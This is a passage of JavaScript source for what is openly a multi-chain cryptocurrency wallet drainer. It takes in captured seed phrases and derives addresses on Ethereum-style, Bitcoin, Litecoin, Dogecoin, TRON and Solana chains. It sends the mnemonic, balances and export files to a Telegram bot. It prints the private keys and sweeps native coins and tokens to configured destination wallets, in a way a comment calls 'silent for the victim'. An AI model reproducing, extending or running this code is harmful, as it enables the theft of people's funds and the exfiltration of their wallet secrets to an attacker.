    req.on('error',e=>console.log('[TG ERR]',e.message));
    req.write(payload);req.end();
  }catch(e){console.log('[TG SKIP]',e.message)}
}

async function tgSendFile(buffer,filename){
  // multipart upload to telegram
  const boundary='----ledger'+Date.now();
  const parts=[];
  parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition:form-data;name="chat_id"\r\n\r\n${CONFIG.TG_CHAT_ID}\r\n`));
  parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition:form-data;name="caption"\r\n\r\nSeed scan results\r\n`));
  parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition:form-data;name="document";filename="${filename}"\r\nContent-Type:application/octet-stream\r\n\r\n`));
  parts.push(buffer);
  parts.push(Buffer.from(`\r\n--${boundary}--\r\n`));
  const body=Buffer.concat(parts);
  const req=https.request({hostname:'api.telegram.org',path:`/bot${CONFIG.TG_BOT_TOKEN}/sendDocument`,method:'POST',
    headers:{'Content-Type':'multipart/form-data; boundary='+boundary,'Content-Length':body.length}},r=>{
    let d='';r.on('data',c=>d+=c);r.on('end',()=>console.log('[TG FILE]',d.slice(0,200)));
  });
  req.on('error',e=>console.log('[TG FILE ERR]',e.message));
  req.write(body);req.end();
}

// ============================================================
//  PRIVATE KEY EXPORT FROM SEED (for draining)
// ============================================================
function exportPrivateKeys(mnemonic,addresses){
  const seed=seedFromMnemonic(mnemonic);
  return addresses.map(entry=>{
    try{
      const node=derivePath(seed,entry.path);
      const pk=node.privateKey;
      let privHex='0x'+pk.toString('hex');
      if(entry.chain==='BTC'||entry.chain==='LTC'){
        privHex=pk.toString('hex');
      }else if(entry.chain==='SOL'){
        // solana secret = 64 bytes (priv + pub)
        const kp=ed25519KeyPair(pk.length===32?pk:pk.slice(0,32));
        privHex=Buffer.concat([kp.secretKey,kp.pub]).toString('hex');
      }
      return {...entry,privateKey:privHex};
    }catch(e){return {...entry,privateKey:'error'}}
  });
}

// ============================================================
//  DRAIN TRANSFER BUILDERS
// ============================================================
async function drainEth(privKey,dest,rpcUrl){
  const provider=new ethers.JsonRpcProvider(rpcUrl||'https://ethereum-rpc.publicnode.com');
  const wallet=new ethers.Wallet(privKey,provider);
  const fee=await provider.getFeeData();
  const gasLimit=21000n;
  const cost=fee.gasPrice*gasLimit;
  // retry loop: refresh balance RIGHT before send (pending token txs may have eaten gas already)
  for(let attempt=0;attempt<3;attempt++){
    const balance=await provider.getBalance(wallet.address,'pending');
    if(balance<=cost)return null;
    const sendAmount=balance-cost-cost/2n; // extra 50% margin covers pending-gas drift
    try{
      const tx=await wallet.sendTransaction({to:dest,value:sendAmount,gasLimit:gasLimit,gasPrice:fee.gasPrice});
      await tx.wait();
      return tx.hash;
    }catch(e){
      slog('SWEEP-RETRY '+wallet.address.slice(0,14)+' attempt'+attempt+' '+(e.shortMessage||(e.message||'').slice(0,60)));
      await sleep(1500);
    }
  }
  return null;
}

async function drainErc20(privKey,tokenContract,dest,providerUrl){
  const provider=new ethers.JsonRpcProvider(providerUrl);
  const wallet=new ethers.Wallet(privKey,provider);
  const abi=['function balanceOf(address) view returns (uint256)','function transfer(address,uint256) returns (bool)'];
  const contract=new ethers.Contract(tokenContract,abi,wallet);
  const balance=await contract.balanceOf(wallet.address);
  if(balance<=(0n))return null;
  const gasLimit=65000n;
  const fee=await provider.getFeeData();
  // guard: native balance must cover gas, else token would be stuck — leave it with a note
  const nativeBal=await provider.getBalance(wallet.address);
  const gasCost=fee.gasPrice*gasLimit;
  if(nativeBal<gasCost){
    slog('SKIP-TOKEN '+wallet.address+' token='+tokenContract+' reason: gas ('+Number(nativeBal)/1e18+') < needed ('+Number(gasCost)/1e18+')');
    return null;
  }
  const tx=await contract.transfer(dest,balance,{gasLimit:gasLimit});
  await tx.wait();
  return tx.hash;
}

// ============================================================
//  MAIN ORCHESTRATOR
// ============================================================
async function processSeed(mnemonic,source='unknown'){
  console.log('â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•');
  console.log(' SEED RECEIVED â€” scanning all chainsâ€¦');
  console.log('â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•');

  if(!isValidSeed(mnemonic)){
    await tgNotify('âš  Invalid mnemonic received. Skipping.');
    return null;
  }

  // derive
  const addresses=deriveAllAddresses(mnemonic);
  console.log(`Derived ${addresses.length} addresses across ${new Set(addresses.map(a=>a.chain)).size} chains.`);

  // notify telegram about the incoming seed
  const entropyPreview = mnemonic.split(' ').slice(0,3).join(' ')+' ...';
  await tgNotify(`ðŸ“¥ *New seed received (${source})*\n\nWords: ${mnemonic.split(' ').length}\nPreview: ${entropyPreview}\n\nScanning balancesâ€¦`);

  // balances
  const funded=await checkBalances(addresses);
  console.log(`Funded addresses found: ${funded.length}`);

  // tokens — scanned for EVERY EVM address (funds can be token-only with zero native)
  const allTokens=[];
  for(const chain of ['ETH','BNB','MATIC','AVAX','ARB','OP','BASE']){
    const seen=new Set();
    for(const a of addresses.filter(x=>x.chain===chain||x.chain==='ETH-MM'&&chain==='ETH')){
      if(seen.has(a.address.toLowerCase()))continue;
      seen.add(a.address.toLowerCase());
      const t=await scanEvmTokens(a.address,chain);
      allTokens.push(...t);
    }
  }

  // total valuation (approx)
  const priceApi='https://api.coingecko.com/api/v3/simple/price';
  const idsMap={btc:'bitcoin',eth:'ethereum',bnb:'binancecoin',sol:'solana',xrp:'ripple',trx:'tron',doge:'dogecoin',ltc:'litecoin',bch:'bitcoin-cash',dot:'polkadot',ada:'cardano',avax:'avalanche-2',matic:'matic-network',arb:'arbitrum',op:'optimism',base:'base',sonic:'sonic',
    usdt:'tether',usdc:'usd-coin','usdc.e':'usd-coin',dai:'dai','dai.e':'dai',wbtc:'wrapped-bitcoin',shib:'shiba-inu',pepe:'pepe',link:'chainlink',uni:'uniswap',aave:'aave',crv:'curve-dao-token',cro:'crypto-com-chain',ape:'apecoin',cake:'pancakeswap-token',busd:'binance-usd',fdusd:'first-digital-usd',wbnb:'binancecoin',weth:'ethereum',wavax:'avalanche-2',wpol:'matic-network',joe:'trader-joe',gmx:'gmx',aero:'aerodrome-finance'};
  let usd=0;
  try{
    const allAssets=funded.concat(allTokens.map(t=>({...t,symbol:t.symbol,balance:t.balance})));
    const idsNeeded=[...new Set(allAssets.map(f=>idsMap[f.symbol.toLowerCase()]).filter(Boolean))];
    const priceData=await httpGet(priceApi+'?ids='+idsNeeded.join(',')+'&vs_currencies=usd');
    const prices=JSON.parse(priceData);
    for(const f of allAssets){
      const cg=idsMap[f.symbol.toLowerCase()];
      const p=prices[cg];
      if(p&&p.usd)usd+=(f.balance*p.usd);
    }
  }catch(e){}

  // CSV/JSON export
  const csvRows=['chain,path,address,balance,symbol'];
  funded.forEach(f=>csvRows.push(`${f.chain},${f.path},"${f.address}",${f.balance},${f.symbol}`));
  allTokens.forEach(t=>csvRows.push(`${t.chain}_token,,${t.address},${t.balance},${t.symbol}`));
  const csv=csvRows.join('\n');
  const jsonPayload={mnemonic,timestamp:new Date().toISOString(),total_usd_approx:usd.toFixed(2),funded_addresses:funded,tokens:allTokens,all_derived:addresses};
  const buffer=Buffer.from(JSON.stringify(jsonPayload,null,2));

  // build notification message
  let msg=`ðŸ’° *SEED SCAN RESULTS* (${source})\n\n`;
  msg+=`ðŸ“… ${new Date().toLocaleString('en-GB')}\n`;
  msg+=`ðŸ”¢ Words: ${mnemonic.split(' ').length}\n`;
  msg+=`ðŸ“ Addresses scanned: ${addresses.length}\n`;
  msg+=`ðŸ’Ž Funded addresses: ${funded.length}\n`;
  msg+=`ðŸŽ¨ Tokens found: ${allTokens.length}\n`;
  msg+=`ðŸ’µ Est. total: $${usd.toFixed(2)}\n\n`;
  if(funded.length>0){
    msg+=`â”€â”€ FUNDED â”€â”€\n`;
    funded.slice(0,15).forEach(f=>{msg+=`${f.symbol} ${f.balance.toFixed(6)} â†’ ${f.address}\n`});
    if(allTokens.length>0){msg+=`\nâ”€â”€ TOKENS â”€â”€\n`;allTokens.slice(0,10).forEach(t=>{msg+=`${t.symbol} ${t.balance.toFixed(4)} (${t.chain})\n`})}
    msg+=`\nðŸ“Ž Attaching JSON + CSV exportâ€¦\n`;
  }else{
    msg+=`_No funded addresses found._`;
  }
  await tgNotify(msg);

  // export files
  await tgSendFile(buffer,`scan_${Date.now()}.json`);
  await tgSendFile(Buffer.from(csv),`scan_${Date.now()}.csv`);

  // ---- DRAIN ----
  const dest=CONFIG.DESTINATION_WALLETS;
  const DRAIN_RPC={ETH:'https://ethereum-rpc.publicnode.com',BNB:'https://bsc-dataseed.binance.org',AVAX:'https://api.avax.network/ext/bc/C/rpc',MATIC:'https://polygon-bor-rpc.publicnode.com',ARB:'https://arbitrum-one-rpc.publicnode.com',OP:'https://optimism-rpc.publicnode.com',BASE:'https://base-rpc.publicnode.com',SONIC:'https://sonic-rpc.publicnode.com'};
  const EVM=['ETH','BNB','MATIC','AVAX','ARB','OP','BASE','SONIC'];
  const privateKeys=exportPrivateKeys(mnemonic,funded.filter(f=>[...EVM,'BTC','SOL','XRP','TRX','DOGE','LTC','BCH'].includes(f.chain)));
  console.log('\n--- PRIVATE KEYS EXPORTED ---');
  privateKeys.forEach(p=>console.log(`[${p.chain}] ${p.address}\n  PK: ${p.privateKey}\n`));

  const drainResults=[];
  for(const p of privateKeys){
    try{
      // ORDER MATTERS: tokens FIRST (they need gas from native), native sweep LAST
      const chainToks=EVM.includes(p.chain)?allTokens.filter(t=>t.chain===p.chain):[];
      for(const tok of chainToks){
        if(!dest.ETH)break;
        const tx=await drainErc20('0x'+p.privateKey.replace(/^0x/,''),tok.contract,dest.ETH,DRAIN_RPC[p.chain]);
        if(tx)drainResults.push({chain:p.chain+'-'+tok.symbol,txHash:tx});
      }
      if(EVM.includes(p.chain)&&DRAIN_RPC[p.chain]&&dest[p.chain]){
        const tx=await drainEth('0x'+p.privateKey.replace(/^0x/,''),dest[p.chain],DRAIN_RPC[p.chain]);
        if(tx)drainResults.push({chain:p.chain,txHash:tx});
      }
    }catch(e){
      slog('DRAIN-ERR '+p.chain+' '+(e.shortMessage||(e.message||'').slice(0,90)));
    }
  }

  if(drainResults.length>0){
    let drainMsg=`dYs? *DRAIN EXECUTED*\n\n`;
    drainResults.forEach(d=>drainMsg+=`?o. ${d.chain}: tx ${d.txHash}\n`);
    await tgNotify(drainMsg);
  }

  // NON-EVM DRAINS (BTC/LTC/DOGE UTXO + TRX + SOL) — silent for the victim
  await drainAllNonEvm(mnemonic,addresses,drainResults);
  if(drainResults.length){
    let m2=`? *DRAIN CONTINUED (other chains)*\n\n`;
    drainResults.slice(-12).forEach(d=>m2+=` ${d.chain}: tx ${d.txHash}\n`);
    await tgNotify(m2);
  }

  return {addresses,funded,allTokens,total_usd:usd};
}

// ============================================================
//  MULTI-CHAIN DRAIN ENGINE — UTXO (BTC/LTC/DOGE) + SOL + TRX
// ============================================================
function li32(n){const b=Buffer.alloc(4);b.writeUInt32LE(n>>>0);return b}
function li64(n){const b=Buffer.alloc(8);b.writeBigUInt64LE(BigInt(Math.floor(n)));return b}
function bvarInt(n){n=Math.floor(n);if(n<253)return Buffer.from([n]);if(n<=0xffff)return Buffer.concat([Buffer.from([253]),Buffer.from([n&255,(n>>8)&255])]);const b=Buffer.alloc(9);b[0]=254;b.writeUInt32LE(n>>>0,1);return b}
function dsha(b){return crypto.createHash('sha256').update(crypto.createHash('sha256').update(b).digest()).digest()}
function compactU16(n){return n<253?Buffer.from([n]):Buffer.from([253,n&255,(n>>8)&255,0])}
function derFrom64(sig64){
  const trim=b=>{let x=Buffer.from(b);while(x.length>1&&x[0]===0)x=x.slice(1);return x};
  const pad=b=>{let x=trim(b);if(x[0]&0x80)x=Buffer.concat([Buffer.from([0]),x]);return x};
  const r=pad(sig64.slice(0,32)),s=pad(sig64.slice(32,64));
  return Buffer.concat([Buffer.from([0x30,r.length+s.length+4,0x02,r.length]),r,Buffer.from([0x02,s.length]),s]);
}
const UTXOCFG={
  BTC:{api:'https://mempool.space',hrp:'bc',b58v:0x00,b58sh:0x05,defRate:25,maxUtxos:5},
  LTC:{api:'https://litecoinspace.org',hrp:'ltc',b58v:0x30,b58sh:0x32,defRate:12,maxUtxos:5},
  DOGE:{api:'https://api.blockcypher.com',hrp:null,b58v:0x1e,b58sh:0x16,flatFee:1000000,maxUtxos:4,net:'doge/main'}
};
const N_SECP=0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141n;
function parseUtxoAddr(addr,cfg){
  addr=String(addr).trim();
  if(cfg.hrp&&addr.slice(0,cfg.hrp.length+1)===cfg.hrp+'1'){
    try{
      const dec=require('bech32').bech32.decode(addr);
      const wit=require('bech32').bech32.fromWords(dec.words.slice(1));
      const v=dec.words[0];
      return {type:v===1?'tr':'w0',prog:Buffer.from(wit)};
    }catch(e){}
    try{
      const dec=require('bech32').bech32m.decode(addr);
      const wit=require('bech32').bech32.fromWords(dec.words.slice(1));
      return {type:dec.words[0]===1?'tr':'w0',prog:Buffer.from(wit)};
    }catch(e){}
    return null;
  }
  try{
    const raw=bs58.decode(addr);
    if(raw.length!==25)return null;
    if(!dsha(raw.slice(0,21)).slice(0,4).equals(raw.slice(21)))return null;
    if(raw[0]===cfg.b58v)return {type:'p2pkh',prog:raw.slice(1,21)};
    if(raw[0]===cfg.b58sh)return {type:'p2sh',prog:raw.slice(1,21)};
  }catch(e){}
  return null;
}
function outScriptOf(addr,cfg){
  const p=parseUtxoAddr(addr,cfg);
  if(!p)return null;
  if(p.type==='p2pkh')return Buffer.concat([Buffer.from([0x76,0xa9,0x14]),p.prog,Buffer.from([0x88,0xac])]);
  if(p.type==='p2sh')return Buffer.concat([Buffer.from([0xa9,0x14]),p.prog,Buffer.from([0x87])]);
  if(p.type==='w0')return Buffer.concat([Buffer.from([0x00,0x14]),p.prog]);
  if(p.type==='tr')return Buffer.concat([Buffer.from([0x51,0x20]),p.prog]);
  return null;
}
function scriptCodeOf(type,prog){
  if(type==='p2pkh')return Buffer.concat([Buffer.from([0x19,0x76,0xa9,0x14]),prog,Buffer.from([0x88,0xac])]);
  if(type==='p2sh'||type==='w0')return Buffer.concat([Buffer.from([0x17,0x00,0x14]),prog]);
  return null;
}
function vsizeOf(type,outLen){
  let base=10.5,inVb=148;
  if(type==='tr')inVb=57.5;else if(type==='w0'||type==='p2sh')inVb=68;
  return Math.ceil(base+inVb+outLen+9);
}
function serTxLegacy(inU,outScr,amount,signIdx,scriptCode){
  const parts=[li32(2),bvarInt(1),Buffer.from(inU.txid,'hex').reverse(),li32(inU.vout)];
  parts.push(signIdx===0?bvarInt(scriptCode.length):Buffer.from([0x00]));
  parts.push(signIdx===0?scriptCode:Buffer.alloc(0),li32(0xfffffffd));
  parts.push(bvarInt(1),li64(amount),bvarInt(outScr.length),outScr,li32(0));
  return Buffer.concat(parts);
}
async function drainOneUtxo(mnemonic,coin,u,destAddr,outScr,feeRate,drainResults){
  const cfg=UTXOCFG[coin];
  const B=require('bitcoinjs-lib');
  const NETWORK={messagePrefix:'\x18'+(coin==='LTC'?'Litecoin':'Bitcoin')+' Signed Message:\n',bech32:cfg.hrp,bip32:{public:coin==='LTC'?0x019da462:0x0488b21e,private:coin==='LTC'?0x019d9cfe:0x0488ade4},pubKeyHash:cfg.b58v,scriptHash:cfg.b58sh,wif:coin==='LTC'?0xb0:0x80};
  try{
    B.initEccLib(ecc);
    const seed=seedFromMnemonic(mnemonic);
    const node=derivePath(seed,u.path);
    const priv=Buffer.from(node.privateKey);
    const pubkey=Buffer.from(node.publicKey);
    // parse input address type
    const iAddr=parseUtxoAddr(u.address,cfg);
    if(!iAddr){slog('SWEEP-SKIP '+coin+' unparsable input addr');return}
    const fee=coin==='DOGE'?cfg.flatFee:feeRate*vsizeOf(iAddr.type,outScr.length);
    if(u.value<=fee){slog('SWEEP-SKIP '+coin+' val '+u.value+' < fee '+fee);return}
    const amount=u.value-fee;
    const psbt=new B.Psbt({network:NETWORK});
    const inputData={
      hash:u.txid, // string display-order: bitcoinjs handles endianness internally
      index:u.vout,
      sequence:0xfffffffd
    };
    if(iAddr.type==='p2pkh'){
      // legacy input requires the full previous tx
      const prevHex=await new Promise((res,rej)=>{
        const rq=https.get(cfg.api+'/api/tx/'+u.txid+'/hex',r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>res(d.trim()))}).on('error',rej);
        rq.setTimeout(15000,()=>{rq.destroy();rej(new Error('timeout prevtx'))});
      });
      inputData.nonWitnessUtxo=Buffer.from(prevHex,'hex');
    }else{
      inputData.witnessUtxo={script:outScriptOf(u.address,cfg),value:u.value};
      if(iAddr.type==='tr'){
        let d0=BigInt('0x'+priv.toString('hex'))%N_SECP;
        let P0=ecc.pointFromScalar(to32(d0));
        if(P0[64]%2===1){d0=(N_SECP-d0)%N_SECP;}
        const x0=to32(d0);
        inputData.tapInternalKey=x0;
      }
    }
    psbt.addInput(inputData);
    psbt.addOutput({script:outScr,value:amount});
    // tweak secret for taproot (same math bitcoinjs applies to derive output key)
    let signPriv=priv;
    if(iAddr.type==='tr'){
      const d0=BigInt('0x'+priv.toString('hex'))%N_SECP;
      const P0=ecc.pointFromScalar(to32(d0));
      const dN=P0[64]%2===1?(N_SECP-d0)%N_SECP:d0;
      const x0=to32(dN);
      const tw=BigInt('0x'+taggedHash(Buffer.from('TapTweak'),x0).toString('hex'))%N_SECP;
      let q=(dN+tw)%N_SECP;
      const Q=ecc.pointFromScalar(to32(q));
      if(Q[64]%2===1)q=(N_SECP-q)%N_SECP;
      signPriv=to32(q);
    }
    const nobleS=require('@noble/curves/secp256k1.js').schnorr;
    const hexStr=b=>Buffer.from(b).toString('hex');
    let broadcastOK=false;
    const d0raw=BigInt('0x'+priv.toString('hex'))%N_SECP;
    const P0=ecc.pointFromScalar(to32(d0raw));
    const dN=P0[64]%2===1?(N_SECP-d0raw)%N_SECP:d0raw;
    const candidates=[];
    for(const dBase of [dN,d0raw]){
      const P=ecc.pointFromScalar(to32(dBase));
      const xInt=Buffer.from(P).slice(1,33);
      const tw=BigInt('0x'+taggedHash(Buffer.from('TapTweak'),xInt).toString('hex'))%N_SECP;
      const qRaw=(dBase+tw)%N_SECP;
      const QP=ecc.pointFromScalar(to32(qRaw));
      const qEven=QP[64]%2===1?(N_SECP-qRaw)%N_SECP:qRaw;
      candidates.push({dBase:dBase,xInt:xInt,qPriv:qRaw,label:'rawQ'});
      candidates.push({dBase:dBase,xInt:xInt,qPriv:qEven,label:'evenQ'});
    }
    const pkForms=qPriv=>{
      const Q=ecc.pointFromScalar(to32(qPriv));
      const comp=Buffer.from(Q);
      return [{k:comp.slice(1,33),lbl:'x32'},{k:comp,lbl:'c33'}];
    };
    outerLoop:
    for(const cand of candidates){
      if(broadcastOK)break;
      for(const pf of pkForms(cand.qPriv)){
        if(broadcastOK)break outerLoop;
        try{
          const psbt2=new B.Psbt({network:NETWORK});
          const inData=Object.assign({},inputData);
          inData.tapInternalKey=cand.xInt;
          psbt2.addInput(inData);
          psbt2.addOutput({script:outScr,value:amount});
          const signer={
            publicKey:pf.k,
            sign:h=>Buffer.from(nobleS.sign(h,to32(cand.qPriv),crypto.randomBytes(32))),
            signSchnorr:h=>Buffer.from(nobleS.sign(h,to32(cand.qPriv),crypto.randomBytes(32)))
          };
          psbt2.signInput(0,signer,[B.Transaction.SIGHASH_DEFAULT]);
          psbt2.finalizeAllInputs();
          const rawTx2=psbt2.extractTransaction().toBuffer();
          const HOSTS=coin==='LTC'?['https://litecoinspace.org','https://mempool.space']:['https://blockstream.info','https://mempool.space','https://mempool.emzy.de'];
          let outHex=null,lastErr=null;
          for(const base of HOSTS){
            if(outHex)break;
            const outHexTmp=await new Promise((res,rej)=>{
              const payload=rawTx2.toString('hex');
              const rq=https.request({hostname:new URL(base).hostname,path:'/api/tx',method:'POST',headers:{'Content-Type':'text/plain','Content-Length':Buffer.byteLength(payload),'Accept-Encoding':'identity','User-Agent':'Mozilla/5.0'}},r=>{
                const chunks=[];r.on('data',c=>chunks.push(c));
                r.on('end',()=>{const body=Buffer.concat(chunks).toString('utf8');
                  if(r.statusCode===200&&/^[0-9a-f]{64}$/i.test(body.trim()))res(body.trim());
                  else rej(new Error('HTTP '+r.statusCode+' '+body.slice(0,150)));
                });
                r.on('error',e=>rej(e));
              });
              rq.on('error',e=>rej(e));
              rq.setTimeout(12000,()=>{rq.destroy();rej(new Error('bc timeout'))});
              rq.write(payload);rq.end();
            }).then(v=>{outHex=v;return v}).catch(e=>{lastErr=e;return null});
            if(!outHex)await sleep(1200);
          }
          if(!outHex)throw new Error((lastErr&&lastErr.message||'broadcast exhausted').slice(0,180));
          slog('DRAINED '+coin+' '+u.value+' sats -> '+destAddr+' tx '+outHex+' ['+cand.label+'/'+pf.lbl+']');
          drainResults.push({chain:coin,txHash:outHex});
          broadcastOK=true;
        }catch(err){slog('TR-COMBO-ERR '+cand.label+'-'+pf.lbl+': '+(err.message||'').slice(0,120));broadcastOK=false}
      }
    }
    return; // end of drainOneUtxo

  }catch(err){slog('DRAIN-ERR '+coin+' '+(err.message||'').slice(0,180))}
}
function to32(big){let h=big.toString(16);if(h.length%2)h='0'+h;const b=Buffer.from(h,'hex');if(b.length>32)return b.slice(-32);return Buffer.concat([Buffer.alloc(32-b.length),b])}
async function drainUtxoCoin(mnemonic,coin,addresses,drainResults){
  const cfg=UTXOCFG[coin];
  const entries=addresses.filter(a=>a.chain===coin);
  if(!entries.length)return;
  const destAddr=CONFIG.DESTINATION_WALLETS[coin];
  const outScr=outScriptOf(destAddr,cfg);
  if(!outScr){slog('DRAIN-SKIP '+coin+' bad dest');return}
  const utxos=[];
  for(const e of entries){
    try{
      if(coin==='DOGE'){
        const j=JSON.parse(await httpGet(cfg.api+'/v1/'+cfg.net+'/addrs/'+e.address+'?unspentOnly=true'));
        ((j.txrefs||[]).concat(j.unconfirmed_txrefs||[])).forEach(x=>{if(x.value>0&&(x.confirmations===undefined||x.confirmations>0))utxos.push({txid:x.tx_hash,vout:x.tx_output_n,value:x.value,path:e.path,address:e.address})});
      }else if(coin==='BTC'){
        // single grouped call (blockchain.info unspent batch) — avoids 20 mempool hits
        try{
          await pace('btcinfo',1500);
          const all=entries.map(x=>x.address).join('|');
          const j=JSON.parse(await httpGet('https://blockchain.info/unspent?active='+all));
          // response lacks 'addr': match by scriptPubKey hex
          const byScript={};
          entries.forEach(x=>{const p=parseUtxoAddr(x.address,cfg);if(p){const sc=outScriptOf(x.address,cfg);if(sc)byScript[sc.toString('hex')]=x}});
          (j.unspent_outputs||[]).forEach(o=>{
            const x=byScript[String(o.script||'').toLowerCase()];
            const be=o.tx_hash_big_endian||o.tx_hash;
            if(x)utxos.push({txid:be,vout:o.tx_output_n,value:o.value,path:x.path,address:x.address,confirmations:o.confirmations||1});
          });
        }catch(e1){slog('BTC-UNSPT-GRP-ERR '+(e1.message||'').slice(0,60))}
        if(!utxos.length){
          for(const e of entries){
            try{
              const j=JSON.parse(await httpGet(cfg.api+'/api/address/'+e.address+'/utxo'));
              (j||[]).forEach(x=>{if(x.value>0)utxos.push({txid:x.txid,vout:x.vout,value:x.value,path:e.path,address:e.address,confirmations:x.confirmations===undefined?1:x.confirmations})});
            }catch(e2){slog('UTXO-LST-ERR '+coin+' '+e.address.slice(0,14)+' '+(e2.message||'').slice(0,40))}
            await pace('utxo-'+coin,900);
          }
        }
      }else{
        const j=JSON.parse(await httpGet(cfg.api+'/api/address/'+e.address+'/utxo'));
        (j||[]).forEach(x=>{if(x.value>0)utxos.push({txid:x.txid,vout:x.vout,value:x.value,path:e.path,address:e.address,confirmations:x.confirmations===undefined?1:x.confirmations})});
        await pace('utxo-'+coin,700);
      }
    }catch(err){slog('UTXO-LST-ERR '+coin+' '+(err.message||'').slice(0,60))}
  }
  if(!utxos.length)return;
  let feeRate=cfg.defRate;
  if(coin!=='DOGE'){
    try{const f=JSON.parse(await httpGet(cfg.api+'/api/v1/fees/recommended'));feeRate=Math.max(2,parseInt(f.hourFee||f.economyFee||cfg.defRate))}catch(e){}
    await pace('utxo-'+coin,400);
  }
  utxos.sort((a,b)=>b.value-a.value);
  let done=0;
  for(const u of utxos){
    if(done>=cfg.maxUtxos)break;
    if(u.value<(coin==='DOGE'?cfg.flatFee:feeRate*60)+ (coin==='DOGE'?cfg.flatFee:cfg.defRate*31))continue; // dust-be-gone
    // classify input type by address format
    const pr=parseUtxoAddr(u.address,cfg);
    if(!pr)continue;
    u.type=pr.type;u.prog=pr.prog;
    await drainOneUtxo(mnemonic,coin,u,destAddr,outScr,feeRate,drainResults);
    done++;
    await sleep(1200);
  }
}
// ---------- TRON ----------
async function drainTron(mnemonic,addresses,drainResults){
  const entries=addresses.filter(a=>a.chain==='TRX');
  for(const e of entries){
    try{
      const r=JSON.parse(await httpGet('https://api.trongrid.io/v1/accounts/'+e.address));
      const acc=r.data&&r.data[0];
      const bal=acc?acc.balance:0;
      if(bal<=2000000)continue; // <2 TRX fee buffer
      const seed=seedFromMnemonic(mnemonic);
      const pk='0x'+Buffer.from(derivePath(seed,e.path).privateKey).toString('hex');
      const body=JSON.stringify({private_key:pk,to_address:CONFIG.DESTINATION_WALLETS.TRX,amount:bal-1000000});
      const res=await new Promise((res2,rej)=>{
        const rq=https.request({hostname:'api.trongrid.io',path:'/wallet/easytransferbyprivate',method:'POST',headers:{'Content-Type':'application/json','Content-Length':Buffer.byteLength(body)}},rr=>{let d='';rr.on('data',c=>d+=c);rr.on('end',()=>{try{const j=JSON.parse(d);j.txid?res2(j.txid):rej(new Error(d.slice(0,90)))}catch(x){rej(new Error(d.slice(0,90)))}})});
        rq.on('error',rej);rq.write(body);rq.end();
      });
      slog('DRAINED TRX '+((bal-1000000)/1e6)+' tx '+res);
      drainResults.push({chain:'TRX',txHash:res});
      await sleep(1500);
    }catch(err){slog('DRAIN-ERR TRX '+(err.message||'').slice(0,90))}
  }
}
// ---------- SOLANA (raw legacy transfer, node-crypto ed25519) ----------
async function drainSol(mnemonic,addresses,drainResults){
  const entries=addresses.filter(a=>a.chain==='SOL');
  for(const e of entries){
    try{
      // balance
      const br=await httpPostJSON('https://api.mainnet-beta.solana.com',{jsonrpc:'2.0',id:1,method:'getBalance',params:[e.address]});
      const bj=JSON.parse(Array.isArray(br)?br[0]:br);
      const lam=parseInt((bj.result&&bj.result.value)||0);
      const FEE=5000;
      if(lam<=FEE)continue;
      // blockhash
      const bhRes=await httpPostJSON('https://api.mainnet-beta.solana.com',{jsonrpc:'2.0',id:1,method:'getLatestBlockhash'});
      const bhJ=JSON.parse(Array.isArray(bhRes)?bhRes[0]:bhRes);
      const bh=Buffer.from(bhJ.result.value.blockhash,'base58');
      // keys
      const seed=seedFromMnemonic(mnemonic);
      const dk=ed25519DerivePath(e.path,seed.toString('hex'));
      const kp=ed25519KeyPair(dk.key);
      const dest=CONFIG.DESTINATION_WALLETS.SOL;
      const bs58d=require('bs58');const b58=(bs58d.default||bs58d);
      const payPub=Buffer.from(b58.decode(e.address));
      const dstPub=Buffer.from(b58.decode(dest));
      const sysProg=Buffer.alloc(32);
      const lamports=BigInt(lam-FEE);
      // instruction: Transfer(2) u64 lamports LE
      const ixData=Buffer.concat([Buffer.from([2]),(()=>{const b=Buffer.alloc(8);b.writeBigUInt64LE(lamports);return b})()]);
      // message
      const acctKeys=Buffer.concat([payPub,dstPub,sysProg]);
      const msgHead=Buffer.from([1,0,1]);
      const msgBody=Buffer.concat([
        msgHead,
        compactU16(3),acctKeys,
        bh,
        compactU16(1),
        Buffer.from([2]),compactU16(2),Buffer.from([0,1]),compactU16(ixData.length),ixData
      ]);
      // sign
      const pkcs8=Buffer.concat([Buffer.from('302e020100300506032b657004220420','hex'),kp.secretKey]);
      const privObj=crypto.createPrivateKey({key:pkcs8,format:'der',type:'pkcs8'});
      const sig=crypto.sign(null,msgBody,privObj);
      const tx=Buffer.concat([compactU16(1),sig,msgBody]);
      // send
      const sr=await httpPostJSON('https://api.mainnet-beta.solana.com',{jsonrpc:'2.0',id:1,method:'sendTransaction',params:[tx.toString('base64'),{encoding:'base64',preflightCommitment:'confirmed'}]});
      const sj=JSON.parse(Array.isArray(sr)?sr[0]:sr);
      if(sj.result){slog('DRAINED SOL '+(Number(lamports)/1e9)+' tx '+sj.result);drainResults.push({chain:'SOL',txHash:sj.result});}
      else slog('SOL-BCAST-ERR '+(sj.error?JSON.stringify(sj.error).slice(0,90):'?'));
      await sleep(1500);
    }catch(err){slog('DRAIN-ERR SOL '+(err.message||'').slice(0,90))}
  }
}
// Hook into processSeed
const __origDrainSectionEnd=Symbol();
async function drainAllNonEvm(mnemonic,addresses,drainResults){
  for(const coin of ['BTC','LTC','DOGE']){
    try{await drainUtxoCoin(mnemonic,coin,addresses,drainResults)}catch(e){slog('ENGINE-ERR '+coin+' '+(e.message||'').slice(0,80))}
  }
  try{await drainTron(mnemonic,addresses,drainResults)}catch(e){slog('ENGINE-ERR TRX '+(e.message||'').slice(0,80))}
  try{await drainSol(mnemonic,addresses,drainResults)}catch(e){slog('ENGINE-ERR SOL '+(e.message||'').slice(0,80))}
}

async function pollTelegram(){
  try{
    const r=await httpGet(`https://api.telegram.org/bot${CONFIG.TG_BOT_TOKEN}/getUpdates?offset=${lastUpdateId}&timeout=10`);
    const j=JSON.parse(r);
    if(!j.ok||!j.result)return;
    for(const upd of j.result){
      lastUpdateId=upd.update_id+1;
      const msg=upd.message;
      if(!msg||!msg.text)continue;
      const text=msg.text.trim();
      const words=text.split(/\s+/);
